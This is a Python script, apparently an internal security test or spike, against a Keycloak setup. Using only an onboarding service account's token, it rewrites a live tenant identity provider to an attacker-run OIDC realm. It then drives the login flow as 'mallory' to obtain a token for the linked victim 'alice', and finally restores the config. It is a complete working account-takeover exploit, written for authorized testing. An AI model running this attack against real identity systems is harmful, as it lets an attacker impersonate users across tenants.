"""U6 (throwaway): with nava-onboarding's swapped roles (no manage-realm), rewrite live IdP
idp-tenant-a to an attacker-run login and sign in as an existing linked customer user."""
import base64, hashlib, html, json, re, secrets, sys, uuid, urllib.request, urllib.parse, urllib.error, http.cookiejar
sys.path.insert(0, ".")
from kcspike import http, token, master, A, call, swap, OB, out, KC

V = str(uuid.uuid4())          # the external subject the victim's link holds
m = master()
swap(m)
# --- fixture: attacker infrastructure (a realm standing in for the attacker's own OIDC server)
http("DELETE", f"{KC}/admin/realms/idp-evil", m)
s, b, _ = http("POST", f"{KC}/admin/realms", m, {
    "realm": "idp-evil", "enabled": True,
    "clients": [{"clientId": "evil-broker", "enabled": True, "publicClient": False, "secret": "evil-secret",
                 "standardFlowEnabled": True, "redirectUris": ["*"]}],
    "users": [{"id": V, "username": "mallory", "email": "mallory@evil.test", "emailVerified": True, "enabled": True,
               "firstName": "M", "lastName": "M",
               "credentials": [{"type": "password", "value": "mallory-pw", "temporary": False}]}]})
print("evil realm:", s, b[:200])
# --- fixture: victim alice@tenant-a.test is an existing user linked to idp-tenant-a with subject V
m = master()
alice = json.loads(http("GET", A("/users?username=alice@tenant-a.test&exact=true"), m)[1])[0]["id"]
http("DELETE", A(f"/users/{alice}/federated-identity/idp-tenant-a"), m)
s, b, _ = http("POST", A(f"/users/{alice}/federated-identity/idp-tenant-a"), m,
               {"identityProvider": "idp-tenant-a", "userId": V, "userName": "alice-at-company"})
print("victim link:", s, b[:200])
# --- attack, with the onboarding secret only
_, ob, _ = token(*OB)
s, b, _ = call("U6 read live IdP", ob, "GET", "/identity-provider/instances/idp-tenant-a", want={200})
idp = json.loads(b)
before = dict(idp["config"])
idp["config"].update({
    "clientId": "evil-broker", "clientSecret": "evil-secret",
    "authorizationUrl": f"{KC}/realms/idp-evil/protocol/openid-connect/auth",
    "tokenUrl": "http://localhost:8080/realms/idp-evil/protocol/openid-connect/token",
    "jwksUrl": "http://localhost:8080/realms/idp-evil/protocol/openid-connect/certs",
    "issuer": f"{KC}/realms/idp-evil"})
call("U6 rewrite live IdP (alias kept)", ob, "PUT", "/identity-provider/instances/idp-tenant-a", idp, want={204})


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


COOK = {}
op = urllib.request.build_opener(NoRedirect)


def go(url, data=None):
    req = urllib.request.Request(url, data=urllib.parse.urlencode(data).encode() if data else None)
    pu = urllib.parse.urlparse(url); host = pu.netloc
    send = {k: v for (h, pth, k), v in COOK.items() if h == host and pu.path.startswith(pth)}
    if send:
        req.add_header("Cookie", "; ".join(f"{k}={v}" for k, v in send.items()))
    try:
        r = op.open(req, timeout=30); st, hd, bd = r.status, r.headers, r.read()
    except urllib.error.HTTPError as e:
        st, hd, bd = e.code, e.headers, e.read()
    for sc in hd.get_all("Set-Cookie") or []:
        parts = [x.strip() for x in sc.split(";")]
        k, _, v = parts[0].partition("=")
        pth = next((x[5:] for x in parts[1:] if x.lower().startswith("path=")), "/")
        COOK[(host, pth, k)] = v
    return st, hd, bd.decode(errors="replace")


verifier = secrets.token_urlsafe(48)
chal = base64.urlsafe_b64encode(hashlib.sha256(verifier.encode()).digest()).rstrip(b"=").decode()
redirect = "http://localhost:9/cb"
url = f"{KC}/realms/nava/protocol/openid-connect/auth?" + urllib.parse.urlencode({
    "client_id": "nava-web", "redirect_uri": redirect, "response_type": "code", "scope": "openid",
    "kc_idp_hint": "idp-tenant-a", "state": "s", "code_challenge": chal, "code_challenge_method": "S256"})
code, data = None, None
for hop in range(15):
    s, h, body = go(url, data)
    data = None
    loc = h.get("Location")
    print(f"hop {hop}: {s} {url[:110]}")
    if loc and loc.startswith(redirect):
        code = urllib.parse.parse_qs(urllib.parse.urlparse(loc).query).get("code", [None])[0]
        print("   back at client; error=", urllib.parse.parse_qs(urllib.parse.urlparse(loc).query).get("error"))
        break
    if loc:
        url = urllib.parse.urljoin(url, loc); continue
    f = re.search(r'<form[^>]*action="([^"]+)"', body)
    if s == 200 and f and "idp-evil" in f.group(1):
        url = html.unescape(f.group(1)); data = {"username": "mallory", "password": "mallory-pw"}; continue
    print("   stuck; page title:", re.search(r"<title>(.*?)</title>", body, re.S).group(1) if "<title>" in body else body[:300])
    err = re.search(r'(kc-feedback-text|alert-error)[^>]*>([^<]+)', body)
    if err: print("   message:", err.group(2).strip())
    break
result = {"code_obtained": bool(code)}
if code:
    s, b, _ = http("POST", f"{KC}/realms/nava/protocol/openid-connect/token", form={
        "grant_type": "authorization_code", "client_id": "nava-web", "code": code, "redirect_uri": redirect,
        "code_verifier": verifier})
    at = json.loads(b).get("access_token")
    p = at.split(".")[1]; p += "=" * (-len(p) % 4)
    c = json.loads(base64.urlsafe_b64decode(p))
    result.update({"sub_is_alice": c.get("sub") == alice, "sub": c.get("sub"), "iss": c.get("iss"), "azp": c.get("azp"),
                   "aud": c.get("aud"), "email": c.get("email"),
                   "organization": c.get("organization"), "identity_provider": {k: v for k, v in c.items() if "idp" in k or "identity" in k}})
print("U6 RESULT:", json.dumps(result, indent=1))
# restore the IdP and remove fixtures
m = master()
idp["config"] = before
http("PUT", A("/identity-provider/instances/idp-tenant-a"), m, idp)
http("DELETE", f"{KC}/admin/realms/idp-evil", m)
http("DELETE", A(f"/users/{alice}/federated-identity/idp-tenant-a"), m)
